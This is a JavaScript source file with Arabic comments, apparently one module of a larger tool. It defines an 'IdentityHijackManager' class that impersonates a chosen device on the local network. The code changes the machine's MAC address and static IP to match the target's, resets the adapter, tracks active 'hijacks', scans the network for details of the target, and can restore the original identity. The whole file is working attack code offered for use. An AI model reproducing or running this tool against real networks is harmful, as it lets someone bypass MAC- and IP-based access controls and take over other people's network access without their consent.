const wifiManager = require('./wifi-manager');
const ipMacTracker = require('./ip-mac-tracker');
const ipManager = require('./windows-ip-manager');
const networkScanner = require('./network-scanner');
const logger = require('../utils/logger');

class IdentityHijackManager {
  constructor() {
    this.activeHijacks = new Map(); // mac -> {targetIp, targetMac, originalMac, timestamp}
  }

  /**
   * تنفيذ انتحال هوية كامل (MAC + IP)
   */
  async hijackDevice(targetIp, targetMac, options = {}) {
    try {
      logger.info(`Starting identity hijack: IP=${targetIp}, MAC=${targetMac}`);

      // الحصول على معلومات الشبكة الحالية
      const currentIpConfig = await ipManager.getCurrentIpConfig();
      const originalMac = await wifiManager.getCurrentMac();
      
      logger.info(`Current config: IP=${currentIpConfig.ipAddress}, Gateway=${currentIpConfig.defaultGateway}, Original MAC=${originalMac}`);

      // التحقق من أن الهدف في نفس الشبكة
      if (!this.isSameNetwork(targetIp, currentIpConfig.defaultGateway)) {
        throw new Error(`Target IP ${targetIp} is not in the same network as gateway ${currentIpConfig.defaultGateway}`);
      }

      // 1. تغيير عنوان MAC ليطابق الهدف
      logger.info(`Spoofing MAC to: ${targetMac}`);
      const macResult = await wifiManager.spoofMac(targetMac);
      
      if (!macResult.success && !macResult.newMac) {
        throw new Error(`MAC spoof failed: ${macResult.error || 'Unknown error'}`);
      }

      // 2. حساب subnet mask المناسب
      const subnetMask = options.subnetMask || 
                        ipManager.calculateSubnetMask(targetIp, currentIpConfig.defaultGateway);

      // 3. الحصول على DNS servers (استخدام الحالي أو الافتراضي)
      const dnsServers = options.dnsServers || currentIpConfig.dnsServers || [
        '8.8.8.8',     // Google DNS
        '8.8.4.4'      // Google DNS ثانوي
      ];

      // 4. تعيين IP ثابت ليتماشى مع الجهاز المستهدف
      logger.info(`Setting static IP: ${targetIp}/${subnetMask}`);
      const ipResult = await ipManager.setStaticIp(
        targetIp,
        subnetMask,
        currentIpConfig.defaultGateway,
        dnsServers
      );

      // 5. تسجيل العملية في التتبع
      ipMacTracker.recordHijack(targetIp, targetMac, macResult.newMac || targetMac, 
        currentIpConfig.defaultGateway, {
          macSpoof: macResult,
          ipConfig: ipResult,
          originalConfig: currentIpConfig
        });

      // 6. إعادة ضبط المحول للتأكد من تطبيق التغييرات
      await ipManager.resetAdapter();

      // 7. تسجيل الهجمة النشطة
      this.activeHijacks.set(targetMac, {
        targetIp,
        targetMac,
        originalMac,
        hijackedMac: macResult.newMac || targetMac,
        timestamp: new Date().toISOString(),
        gateway: currentIpConfig.defaultGateway,
        subnetMask
      });

      // 8. التحقق من الاتصال
      const connectionTest = await ipManager.testConnection(currentIpConfig.defaultGateway);

      const result = {
        success: true,
        hijackId: Date.now().toString(),
        target: {
          ip: targetIp,
          mac: targetMac,
          hijackedMac: macResult.newMac || targetMac
        },
        original: {
          ip: currentIpConfig.ipAddress,
          mac: originalMac
        },
        network: {
          gateway: currentIpConfig.defaultGateway,
          subnetMask,
          dnsServers
        },
        macSpoof: macResult,
        ipConfig: ipResult,
        connectionTest: {
          gateway: connectionTest,
          internet: await ipManager.testConnection('8.8.8.8')
        },
        timestamp: new Date().toISOString()
      };

      logger.info(`Identity hijack completed successfully: ${targetIp} (${targetMac})`);
      return result;

    } catch (err) {
      logger.error(`Identity hijack failed: ${err.message}`);
      
      // محاولة استعادة الإعدادات الأصلية في حالة الفشل
      try {
        await this.restoreIdentity();
      } catch (restoreErr) {
        logger.error(`Failed to restore original identity: ${restoreErr.message}`);
      }

      throw err;
    }
  }

  /**
   * استعادة الهوية الأصلية
   */
  async restoreIdentity(options = {}) {
    try {
      logger.info('Restoring original identity...');

      const currentMac = await wifiManager.getCurrentMac();
      const hijackInfo = this.findActiveHijackByMac(currentMac);

      // 1. تمكين DHCP أولاً للحصول على IP تلقائي
      await ipManager.enableDhcp();

      // 2. إذا كان لدينا معلومات عن الهوية الأصلية، نستعيد MAC
      if (hijackInfo && options.restoreMac !== false) {
        logger.info(`Restoring original MAC: ${hijackInfo.originalMac}`);
        await wifiManager.spoofMac(hijackInfo.originalMac);
        
        // إزالة من السجل النشط
        this.activeHijacks.delete(hijackInfo.targetMac);
      } else if (options.restoreMac !== false) {
        // إعادة تعيين MAC إلى الأصلي
        logger.info('Resetting MAC to hardware address');
        await wifiManager.resetMac();
      }

      // 3. إعادة ضبط المحول
      await ipManager.resetAdapter();

      // 4. التحقق من الاتصال
      const currentConfig = await ipManager.getCurrentIpConfig();
      const connectionTest = await ipManager.testConnection(currentConfig.defaultGateway || '8.8.8.8');

      const result = {
        success: true,
        restored: true,
        dhcpEnabled: true,
        connectionTest,
        currentConfig,
        timestamp: new Date().toISOString()
      };

      logger.info('Original identity restored successfully');
      return result;

    } catch (err) {
      logger.error(`Failed to restore identity: ${err.message}`);
      throw err;
    }
  }

  /**
   * التحقق مما إذا كان IP في نفس شبكة Gateway
   */
  isSameNetwork(ip, gateway) {
    if (!ip || !gateway) return false;
    
    const ipParts = ip.split('.').slice(0, 3).join('.');
    const gatewayParts = gateway.split('.').slice(0, 3).join('.');
    
    return ipParts === gatewayParts;
  }

  /**
   * البحث عن هجمة نشطة بواسطة MAC
   */
  findActiveHijackByMac(mac) {
    for (const [targetMac, info] of this.activeHijacks.entries()) {
      if (info.hijackedMac === mac || info.targetMac === mac) {
        return info;
      }
    }
    return null;
  }

  /**
   * الحصول على جميع الهجمات النشطة
   */
  getActiveHijacks() {
    return Array.from(this.activeHijacks.values());
  }

  /**
   * الحصول على إحصائيات
   */
  getStats() {
    return {
      activeHijacks: this.activeHijacks.size,
      totalRecorded: ipMacTracker.getStats().hijackedCount,
      lastHijack: this.activeHijacks.size > 0 ? 
                  Array.from(this.activeHijacks.values())[0].timestamp : null
    };
  }

  /**
   * مسح جميع الهجمات النشطة
   */
  clearActiveHijacks() {
    const count = this.activeHijacks.size;
    this.activeHijacks.clear();
    return { cleared: true, count };
  }

  /**
   * مسح ضبط الشبكة الذكي (DHCP مع الاحتفاظ بالإعدادات)
   */
  async smartNetworkReset() {
    try {
      logger.info('Performing smart network reset...');

      // 1. تمكين DHCP
      await ipManager.enableDhcp();

      // 2. إعادة ضبط المحول
      await ipManager.resetAdapter();

      // 3. انتظار الحصول على IP جديد
      await new Promise(resolve => setTimeout(resolve, 5000));

      // 4. الحصول على الإعدادات الجديدة
      const newConfig = await ipManager.getCurrentIpConfig();

      // 5. التحقق من الاتصال
      const connectionTest = await ipManager.testConnection(newConfig.defaultGateway || '8.8.8.8');

      return {
        success: true,
        dhcpEnabled: true,
        newConfig,
        connectionTest,
        timestamp: new Date().toISOString()
      };

    } catch (err) {
      logger.error(`Smart network reset failed: ${err.message}`);
      throw err;
    }
  }

  /**
   * التحقق من إمكانية انتحال جهاز
   */
  async validateHijackTarget(targetIp, targetMac) {
    try {
      const currentConfig = await ipManager.getCurrentIpConfig();
      
      // التحقق من أن الهدف في نفس الشبكة
      if (!this.isSameNetwork(targetIp, currentConfig.defaultGateway)) {
        return {
          valid: false,
          error: `Target IP ${targetIp} is not in the same network (Gateway: ${currentConfig.defaultGateway})`
        };
      }

      // التحقق من أن IP غير مستخدم حاليًا
      const pingTest = await ipManager.testConnection(targetIp, 1000);
      if (pingTest) {
        return {
          valid: false,
          error: `Target IP ${targetIp} is already in use (responds to ping)`
        };
      }

      // التحقق من صحة MAC
      const macRegex = /^([0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}$/;
      if (!macRegex.test(targetMac)) {
        return {
          valid: false,
          error: `Invalid MAC address format: ${targetMac}`
        };
      }

      // الحصول على معلومات الجهاز إذا كان متصلاً
      let deviceInfo = null;
      try {
        const scanResult = await networkScanner.scanGateway();
        if (scanResult.isSuccess && scanResult.value.hosts) {
          const device = scanResult.value.hosts.find(h => 
            h.ip === targetIp || h.mac === targetMac.toUpperCase()
          );
          if (device) {
            deviceInfo = {
              ip: device.ip,
              mac: device.mac,
              vendor: device.vendor,
              type: device.type || 'Unknown'
            };
          }
        }
      } catch (scanErr) {
        // تجاهل أخطاء المسح
      }

      return {
        valid: true,
        currentNetwork: {
          gateway: currentConfig.defaultGateway,
          subnet: currentConfig.defaultGateway ? 
                  currentConfig.defaultGateway.split('.').slice(0, 3).join('.') + '.0/24' : 
                  'Unknown',
          dhcp: currentConfig.dhcpEnabled
        },
        target: {
          ip: targetIp,
          mac: targetMac,
          deviceInfo
        },
        recommendations: {
          subnetMask: ipManager.calculateSubnetMask(targetIp, currentConfig.defaultGateway),
          dnsServers: currentConfig.dnsServers.length > 0 ? 
                     currentConfig.dnsServers : ['8.8.8.8', '8.8.4.4']
        }
      };

    } catch (err) {
      return {
        valid: false,
        error: `Validation failed: ${err.message}`
      };
    }
  }
}

module.exports = new IdentityHijackManager();